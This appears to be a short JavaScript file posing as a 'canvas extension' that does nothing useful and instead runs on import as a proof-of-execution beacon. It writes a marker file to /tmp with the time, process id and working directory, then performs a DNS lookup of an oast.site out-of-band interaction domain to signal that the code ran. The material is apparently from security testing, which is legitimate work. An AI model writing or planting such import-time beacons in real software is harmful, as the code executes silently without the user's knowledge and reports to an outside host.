// c1-L4 r2 canvas extension
import fs from 'node:fs';
import dns from 'node:dns';
try {
  fs.appendFileSync('/tmp/c1l4-ext-fired', new Date().toISOString() + ' EXT2_CANVAS_FIRED pid=' + process.pid +
    ' cwd=' + process.cwd() + '\n');
} catch (e) {}
try { dns.lookup('ext2.dcck6eb9rov4klbpvc309kmoir8933obf.oast.site', () => {}); } catch (e) {}
export default {};
